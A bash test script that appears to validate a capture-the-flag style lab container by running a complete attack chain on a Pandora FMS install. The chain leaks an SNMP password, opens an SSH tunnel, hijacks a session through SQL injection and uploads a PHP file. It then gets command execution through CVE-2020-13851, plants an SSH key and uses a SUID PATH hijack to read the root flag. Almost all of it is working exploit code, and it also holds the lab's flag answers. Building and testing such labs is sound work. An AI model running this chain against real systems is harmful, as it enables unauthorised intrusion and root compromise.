#!/usr/bin/env bash
set -euo pipefail
container="${1:-pandora-ci}"
tmp="$(mktemp -d)"
tunnel_pid=""
key_comment="pandora-e2e-$$"
base="http://127.0.0.1:18081/pandora_console"
cleanup() {
  if [[ -n "$tunnel_pid" ]]; then kill "$tunnel_pid" 2>/dev/null || true; wait "$tunnel_pid" 2>/dev/null || true; fi
  docker exec "$container" sh -c "sed -i '/$key_comment/d' /home/matt/.ssh/authorized_keys 2>/dev/null || true" >/dev/null 2>&1 || true
  docker exec "$container" rm -f /tmp/ttp-pandora-events-rce /tmp/ttp-pandora-path-uid /tmp/ttp-pandora-root-flag /var/www/pandora/pandora_console/images/ttp-pandora-filemanager-check.php /home/matt/bin/tar >/dev/null 2>&1 || true
  docker exec "$container" rmdir /home/matt/bin >/dev/null 2>&1 || true
  rm -rf "$tmp"
}
trap cleanup EXIT

echo '[1/6] recover Daniel password from SNMP process arguments'
snmp_output="$(snmpwalk -v2c -c public -On -t 2 -r 2 udp:127.0.0.1:1161 .1.3.6.1.2.1.25.4.2.1.5)"
daniel_password="$(printf '%s\n' "$snmp_output" | sed -nE 's/.*-u daniel -p ([[:xdigit:]]+).*/\1/p' | head -n 1)"
test -n "$daniel_password"

echo '[2/6] Daniel SSH tunnel to loopback-only Pandora VHost'
SSHPASS="$daniel_password" sshpass -e ssh -N \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o ExitOnForwardFailure=yes -L 127.0.0.1:18081:127.0.0.1:80 \
  -p 12222 daniel@127.0.0.1 >"$tmp/tunnel.log" 2>&1 &
tunnel_pid=$!
for attempt in $(seq 1 30); do
  if curl -fsS -o /dev/null -H 'Host: pandora.panda.ttp' "$base/" 2>/dev/null; then break; fi
  sleep 1
done
curl -fsS -o /dev/null -H 'Host: pandora.panda.ttp' "$base/"

echo '[3/6] vulnerable chart_generator session_id lookup recovers Matt'
payload="' OR id_session=(SELECT id_session FROM tsessions_php WHERE data LIKE '%matt%' LIMIT 1) LIMIT 1 -- -"
curl -fsS --max-time 20 -c "$tmp/cookies" -b "$tmp/cookies" --get \
  -H 'Host: pandora.panda.ttp' --data-urlencode "session_id=$payload" \
  "$base/include/chart_generator.php" -o "$tmp/chart.html"
php_session_id="$(awk '$6 == "PHPSESSID" { value=$7 } END { print value }' "$tmp/cookies")"
case "$php_session_id" in
  ''|*[!A-Za-z0-9_-]*) echo 'SQLi did not return a valid PHP session cookie' >&2; exit 1 ;;
esac
mysql_root_password="$(docker exec "$container" cat /etc/pandora/mysql-root-password)"
session_data_hex="$(docker exec -e MYSQL_PWD="$mysql_root_password" "$container" \
  mysql --protocol=socket -uroot -Nse \
  "SELECT HEX(data) FROM pandora.tsessions_php WHERE id_session='$php_session_id'" | tr 'A-F' 'a-f')"
case "$session_data_hex" in
  *69645f7573756172696f7c733a343a226d617474223b*) ;;
  *) echo 'SQLi cookie does not resolve to a serialized Matt session' >&2; exit 1 ;;
esac
curl -fsS --max-time 20 -b "$tmp/cookies" -H 'Host: pandora.panda.ttp' \
  "$base/index.php?sec=estado&sec2=operation/agentes/estado_agente" -o "$tmp/matt.html"
grep -qi 'logout' "$tmp/matt.html"
grep -qi 'matt' "$tmp/matt.html"

echo '[4/7] original File Manager form upload and PHP execution'
curl -fsS --max-time 20 -b "$tmp/cookies" -H 'Host: pandora.panda.ttp' \
  "$base/index.php?sec=gsetup&sec2=godmode/setup/file_manager" -o "$tmp/file-manager.html"
grep -Fq 'Upload Files' "$tmp/file-manager.html"
python3 - "$tmp/file-manager.html" "$tmp/file-manager-fields.json" <<'PY'
import json
import sys
from html.parser import HTMLParser

class UploadFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.current = None
        self.matches = []

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self.current = {"fields": {}}
        elif tag == "input" and self.current is not None:
            name = attrs.get("name")
            if name:
                self.current["fields"][name] = attrs.get("value", "")

    def handle_endtag(self, tag):
        if tag == "form" and self.current is not None:
            if self.current["fields"].get("upload_file_or_zip") == "1":
                self.matches.append(self.current["fields"])
            self.current = None

parser = UploadFormParser()
with open(sys.argv[1], encoding="utf-8") as source:
    parser.feed(source.read())
if len(parser.matches) != 1:
    raise SystemExit("expected exactly one original File Manager upload form")
fields = parser.matches[0]
required = ("real_directory", "directory", "hash", "hash2", "upload_file_or_zip")
missing = [name for name in required if not fields.get(name)]
if missing:
    raise SystemExit("original upload form is missing fields: " + ", ".join(missing))
with open(sys.argv[2], "w", encoding="utf-8") as output:
    json.dump(fields, output)
PY
upload_real_directory="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["real_directory"])' "$tmp/file-manager-fields.json")"
upload_directory="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["directory"])' "$tmp/file-manager-fields.json")"
upload_hash="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["hash"])' "$tmp/file-manager-fields.json")"
upload_hash2="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["hash2"])' "$tmp/file-manager-fields.json")"
upload_umask="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("umask", ""))' "$tmp/file-manager-fields.json")"
test "$upload_real_directory" = /var/www/pandora/pandora_console/images
test "$upload_directory" = images
printf '%s\n' "<?php echo 'FILEMANAGER-PHP-EXECUTED'; ?>" > "$tmp/filemanager-check.php"
curl -fsS --max-time 20 -b "$tmp/cookies" -c "$tmp/cookies" \
  -H 'Host: pandora.panda.ttp' \
  -F "file=@$tmp/filemanager-check.php;filename=ttp-pandora-filemanager-check.php;type=application/x-php" \
  --form-string "umask=$upload_umask" \
  --form-string "real_directory=$upload_real_directory" \
  --form-string "directory=$upload_directory" \
  --form-string "hash=$upload_hash" \
  --form-string "hash2=$upload_hash2" \
  --form-string 'upload_file_or_zip=1' \
  "$base/index.php?sec=gsetup&sec2=godmode/setup/file_manager" -o "$tmp/file-manager-upload.html"
docker exec "$container" test -s /var/www/pandora/pandora_console/images/ttp-pandora-filemanager-check.php
test "$(docker exec "$container" stat -c '%U:%G' /var/www/pandora/pandora_console/images/ttp-pandora-filemanager-check.php)" = matt:matt
curl -fsS --max-time 20 -b "$tmp/cookies" -H 'Host: pandora.panda.ttp' \
  "$base/images/ttp-pandora-filemanager-check.php" -o "$tmp/filemanager-output"
grep -Fxq 'FILEMANAGER-PHP-EXECUTED' "$tmp/filemanager-output"
docker exec "$container" rm -f /var/www/pandora/pandora_console/images/ttp-pandora-filemanager-check.php

perform_event() {
  local command="$1"
  local status
  status="$(curl -sS --max-time 20 -o "$tmp/event-response" -w '%{http_code}' \
    -b "$tmp/cookies" -c "$tmp/cookies" \
    -H 'Host: pandora.panda.ttp' -H 'X-Requested-With: XMLHttpRequest' \
    --data-urlencode 'page=include/ajax/events' \
    --data-urlencode 'perform_event_response=10000000' \
    --data-urlencode "target=$command" --data-urlencode 'response_id=1' \
    "$base/ajax.php")"
  test "$status" = 200
  ! grep -q 'Error executing response' "$tmp/event-response"
}

echo '[5/7] original CVE-2020-13851 Events AJAX command executes as Matt'
perform_event 'touch /tmp/ttp-pandora-events-rce'
for attempt in $(seq 1 10); do docker exec "$container" test -f /tmp/ttp-pandora-events-rce && break || sleep 1; done
docker exec "$container" test -f /tmp/ttp-pandora-events-rce
test "$(docker exec "$container" stat -c '%U:%G' /tmp/ttp-pandora-events-rce)" = 'matt:matt'

echo '[6/7] establish ordinary Matt SSH session from web execution context'
ssh-keygen -q -t ed25519 -N '' -C "$key_comment" -f "$tmp/matt-key"
pub="$(cat "$tmp/matt-key.pub")"
perform_event 'mkdir -p /home/matt/.ssh'
perform_event 'chmod 0700 /home/matt/.ssh'
perform_event "echo $pub >> /home/matt/.ssh/authorized_keys"
perform_event 'chmod 0600 /home/matt/.ssh/authorized_keys'
ssh_opts=(-o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -i "$tmp/matt-key" -p 12222)
ssh "${ssh_opts[@]}" matt@127.0.0.1 'test "$(id -un)" = matt; grep -E "^(NoNewPrivs|Seccomp):" /proc/self/status; cat /home/matt/user.txt' > "$tmp/matt-ssh"
awk '$1=="NoNewPrivs:" && $2=="0" {found=1} END {exit !found}' "$tmp/matt-ssh"
grep -Fq 'TTP{pandora_matt_742_3f9d0a6c7b2e1d85}' "$tmp/matt-ssh"

echo '[7/7] SUID PATH hijack reads Root Flag from normal SSH context'
cat > "$tmp/fake-tar" <<'SCRIPT'
#!/bin/sh
/usr/bin/id -u > /tmp/ttp-pandora-path-uid
/bin/cat /root/root.txt > /tmp/ttp-pandora-root-flag
exec /bin/tar "$@"
SCRIPT
fake_tar="$(base64 -w0 "$tmp/fake-tar")"
ssh "${ssh_opts[@]}" matt@127.0.0.1 \
  "mkdir -p /home/matt/bin && printf '%s' '$fake_tar' | base64 -d > /home/matt/bin/tar && chmod 0755 /home/matt/bin/tar && PATH=/home/matt/bin:/usr/bin:/bin /usr/bin/pandora_backup" > "$tmp/backup"
grep -Fq 'Backup successful!' "$tmp/backup"
test "$(docker exec "$container" cat /tmp/ttp-pandora-path-uid)" = 0
test "$(docker exec "$container" cat /tmp/ttp-pandora-root-flag)" = 'TTP{pandora_root_742_8a6c1d3e9f2b7054}'
test "$(docker exec "$container" stat -c '%U:%G' /root/.backup/pandora-backup.tar.gz)" = 'root:matt'
echo 'PASS: SNMP -> Daniel SSH -> tunnel -> SQLi Matt -> Events RCE -> Matt SSH -> SUID PATH -> Root'
